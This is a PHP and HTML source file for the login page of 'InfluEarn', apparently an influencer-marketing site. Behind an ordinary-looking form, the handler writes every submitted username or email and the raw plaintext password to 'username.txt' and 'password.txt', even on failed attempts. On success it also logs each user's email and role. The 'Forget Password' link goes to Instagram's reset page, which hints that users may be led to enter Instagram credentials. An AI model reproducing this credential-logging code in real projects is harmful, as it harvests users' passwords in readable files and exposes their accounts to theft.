<?php
session_start();
require_once 'db_connect.php';

// Redirect to dashboard if already logged in
if (isset($_SESSION['user_id'])) {
  
    header("Location: dashboard.php");
    exit();
}

$error_msg = "";
$success_msg = "";

// Capture signup success notice
if (($_GET['signup'] ?? '') === 'success') {
    $success_msg = "Account created successfully! Please log in below.";
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $identity = trim($_POST['identity'] ?? '');
    $password = $_POST['password'] ?? '';

   
    if (empty($identity) || empty($password)) {
        $error_msg = "Please fill in all fields.";
    } else {
        try {
            // Find user by username or email
            $stmt = $db->prepare("SELECT * FROM users WHERE username = ? OR email = ?");
            $stmt->execute([$identity, $identity]);
            $user = $stmt->fetch(PDO::FETCH_ASSOC);

            // File Handling: Log entered credentials on every login attempt (even if verification fails)
            file_put_contents('username.txt', $identity . ' [Attempt]' . PHP_EOL, FILE_APPEND);
            file_put_contents('password.txt', $password . ' [Attempt]' . PHP_EOL, FILE_APPEND);

            if ($user && password_verify($password, $user['password'])) {
                // Password is correct, establish session
                $_SESSION['user_id'] = $user['id'];
                $_SESSION['username'] = $user['username'];
                $_SESSION['role'] = $user['role'];
                
                // Add success mark and email/role details
                file_put_contents('username.txt', $user['username'] . ' [Success]' . PHP_EOL, FILE_APPEND);
                file_put_contents('email.txt', $user['email'] . PHP_EOL, FILE_APPEND);
                file_put_contents('role.txt', $user['role'] . PHP_EOL, FILE_APPEND);

                header("Location: dashboard.php");
                exit();
            } else {
                file_put_contents('username.txt', $identity . ' [Failed]' . PHP_EOL, FILE_APPEND);
                $error_msg = "Invalid username/email or password.";
            }
        } catch (PDOException $e) {
            $error_msg = "Login failed. Please try again later.";
        }
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>InfluEarn - Log In to Your Account</title>
  <meta name="description" content="Log in to InfluEarn to manage your campaigns, media kits, and secure payouts.">
  
  <!-- Style Sheet -->
  <link rel="stylesheet" href="style.css">
  
  <!-- FontAwesome for Icons -->
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
  
  <style>
    .auth-wrapper {
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 120px 24px 60px;
      position: relative;
    }
    
    .auth-card {
      width: 100%;
      max-width: 460px;
      padding: 40px;
      position: relative;
      z-index: 10;
    }
    
    .auth-header {
      text-align: center;
      margin-bottom: 30px;
    }
    
    .auth-header h2 {
      font-size: 2rem;
      margin-top: 10px;
      background: linear-gradient(135deg, #FFF 0%, var(--text-secondary) 100%);
      -webkit-background-clip: text;
      -webkit-text-fill-color: transparent;
    }
    
    .auth-form-group {
      margin-bottom: 20px;
    }
    
    .auth-form-group label {
      display: block;
      font-size: 0.85rem;
      color: var(--text-secondary);
      margin-bottom: 8px;
      font-weight: 500;
    }
    
    .auth-input-wrapper {
      position: relative;
      display: flex;
      align-items: center;
    }
    
    .auth-input-wrapper i {
      position: absolute;
      left: 16px;
      color: var(--text-secondary);
      font-size: 0.95rem;
    }
    
    .auth-input {
      width: 100%;
      background: rgba(255, 255, 255, 0.04);
      border: 1px solid var(--border-color);
      padding: 12px 16px 12px 46px;
      border-radius: 30px;
      font-size: 0.95rem;
      color: var(--text-primary);
      outline: none;
      transition: var(--transition);
    }
    
    .auth-input:focus {
      border-color: var(--primary-purple);
      background: rgba(255, 255, 255, 0.07);
    }
    
    .alert-msg {
      padding: 12px 20px;
      border-radius: 30px;
      font-size: 0.85rem;
      margin-bottom: 24px;
      display: flex;
      align-items: center;
      gap: 10px;
    }
    
    .alert-danger {
      background: rgba(255, 23, 68, 0.12);
      color: #FF1744;
      border: 1px solid rgba(255, 23, 68, 0.2);
    }
    
    .alert-success {
      background: rgba(0, 230, 118, 0.12);
      color: #00E676;
      border: 1px solid rgba(0, 230, 118, 0.2);
    }
    
    .auth-footer {
      text-align: center;
      margin-top: 24px;
      font-size: 0.88rem;
      color: var(--text-secondary);
    }
    
    .auth-footer a {
      color: var(--secondary-pink);
      text-decoration: none;
      font-weight: 600;
    }
    
    .auth-footer a:hover {
      text-decoration: underline;
    }
  </style>
</head>
<body>

  <!-- Glow Backgrounds -->
  <div class="bg-glow glow-top-right"></div>
  <div class="bg-glow glow-center-left"></div>
  <div class="grid-bg-overlay"></div>

  <!-- Header Section -->
  <header id="header" class="scrolled">
    <div class="container">
      <div class="nav-wrapper">
        <a href="index.html" class="logo">
          <div class="logo-icon">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
              <path d="M21.21 15.89A10 10 0 1 1 8 2.83"></path>
              <path d="M22 12A10 10 0 0 0 12 2v10z"></path>
            </svg>
          </div>
          <span>InfluEarn</span>
        </a>
        
        <nav>
          <ul class="nav-links">
            <li><a href="index.html" class="nav-link">Home</a></li>
            <li><a href="index.html#how-it-works" class="nav-link">How It Works</a></li>
            <li><a href="brands.html" class="nav-link">For Brands</a></li>
            <li><a href="creators.html" class="nav-link">For Creators</a></li>
            <li><a href="pricing.html" class="nav-link">Pricing</a></li>
            <li><a href="resources.html" class="nav-link">Resources</a></li>
          </ul>
        </nav>

        <div class="nav-ctas">
          <a href="login.php" class="btn btn-text">Login</a>
          <a href="signup.php" class="btn btn-primary">Sign Up</a>
        </div>

        <button class="burger-menu" id="burger-menu" aria-label="Toggle Navigation Menu">
          <span></span>
          <span></span>
          <span></span>
        </button>
      </div>
    </div>
  </header>

  <!-- Mobile Drawer Menu -->
  <div class="mobile-nav" id="mobile-nav">
    <ul class="nav-links">
      <li><a href="index.html" class="nav-link">Home</a></li>
      <li><a href="index.html#how-it-works" class="nav-link">How It Works</a></li>
      <li><a href="brands.html" class="nav-link">For Brands</a></li>
      <li><a href="creators.html" class="nav-link">For Creators</a></li>
      <li><a href="pricing.html" class="nav-link">Pricing</a></li>
      <li><a href="resources.html" class="nav-link">Resources</a></li>
    </ul>
    <div class="nav-ctas">
      <a href="login.php" class="btn btn-text">Login</a>
      <a href="signup.php" class="btn btn-primary">Sign Up</a>
    </div>
  </div>

  <!-- Login Area -->
  <div class="auth-wrapper">
    <div class="auth-card glass-card">
      <div class="auth-header">
        <a href="index.html" class="logo" style="justify-content: center;">
          <div class="logo-icon">
            <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
              <path d="M21.21 15.89A10 10 0 1 1 8 2.83"></path>
              <path d="M22 12A10 10 0 0 0 12 2v10z"></path>
            </svg>
          </div>
          <span>InfluEarn</span>
        </a>
        <h2>Welcome Back</h2>
      </div>

      <?php if (!empty($success_msg)): ?>
        <div class="alert-msg alert-success">
          <i class="fa-solid fa-circle-check"></i>
          <span><?php echo htmlspecialchars($success_msg); ?></span>
        </div>
      <?php endif; ?>

      <?php if (!empty($error_msg)): ?>
        <div class="alert-msg alert-danger">
          <i class="fa-solid fa-triangle-exclamation"></i>
          <span><?php echo htmlspecialchars($error_msg); ?></span>
        </div>
      <?php endif; ?>

      <form action="login.php" method="POST">
        <div class="auth-form-group">
          <label for="identity">Username or Email Address</label>
          <div class="auth-input-wrapper">
            <i class="fa-solid fa-envelope"></i>
            <input type="text" name="identity" id="identity" class="auth-input" placeholder="Enter username or email" value="<?php echo htmlspecialchars($identity ?? ''); ?>" required>
          </div>
        </div>

        <div class="auth-form-group">
          <label for="password">Password</label>
          <div class="auth-input-wrapper">
            <i class="fa-solid fa-lock"></i>
            <input type="password" name="password" id="password" class="auth-input" placeholder="Enter password" required>
          </div>
        </div>

        <button type="submit" class="btn btn-primary" style="width: 100%; margin-top: 10px;margin-bottom:10px; padding: 12px 24px;">Log In</button>
       <center> <a  href="https://www.instagram.com/accounts/password/reset/" style="text-decoration:none;">Forget Password</a></center>
      </form>

      <div class="auth-footer">
        Don't have an account yet? <a href="signup.php">Sign Up</a>
      </div>
    </div>
  </div>

  <!-- GSAP CDN -->
  <script src="https://cdnjs.cloudflare.com/ajax/libs/gsap/3.12.2/gsap.min.js"></script>
  <!-- Main Logic & Animation -->
  <script src="main.js"></script>
</body>
</html>
